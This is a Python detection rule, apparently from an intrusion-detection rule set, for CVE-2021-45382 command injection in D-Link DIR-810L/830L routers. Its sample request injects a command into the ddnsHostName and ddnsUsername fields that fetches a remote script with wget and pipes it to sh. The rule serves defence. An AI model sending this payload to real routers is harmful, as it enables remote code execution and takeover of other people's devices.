from detection.rules.rule import Rule, Route, Extract, Sample


class Cve_2021_45382(Rule):

    cve = "CVE-2021-45382"
    description = "D-Link routers ddns_check.ccp remote command execution"
    tags = ('kev', 'iot', 'rce')
    routes = (
        Route('POST', path='/ddns_check.ccp',
              extract=(Extract('form', 'ddnsHostName'), Extract('form', 'ddnsUsername'))),
    )
    keywords = ('DIR-810L', 'DIR-830L')
    samples = (
        Sample('POST', '/ddns_check.ccp',
               body='ccp_act=doCheck&ddnsHostName=%3Bwget%20http%3A%2F%2F203.0.113.5%2Fx%20-O-%7Csh%3B'
                    '&ddnsUsername=%3Bwget%20http%3A%2F%2F203.0.113.5%2Fx%20-O-%7Csh%3B&ddnsPassword=123',
               command=';wget http://203.0.113.5/x -O-|sh;'),
    )
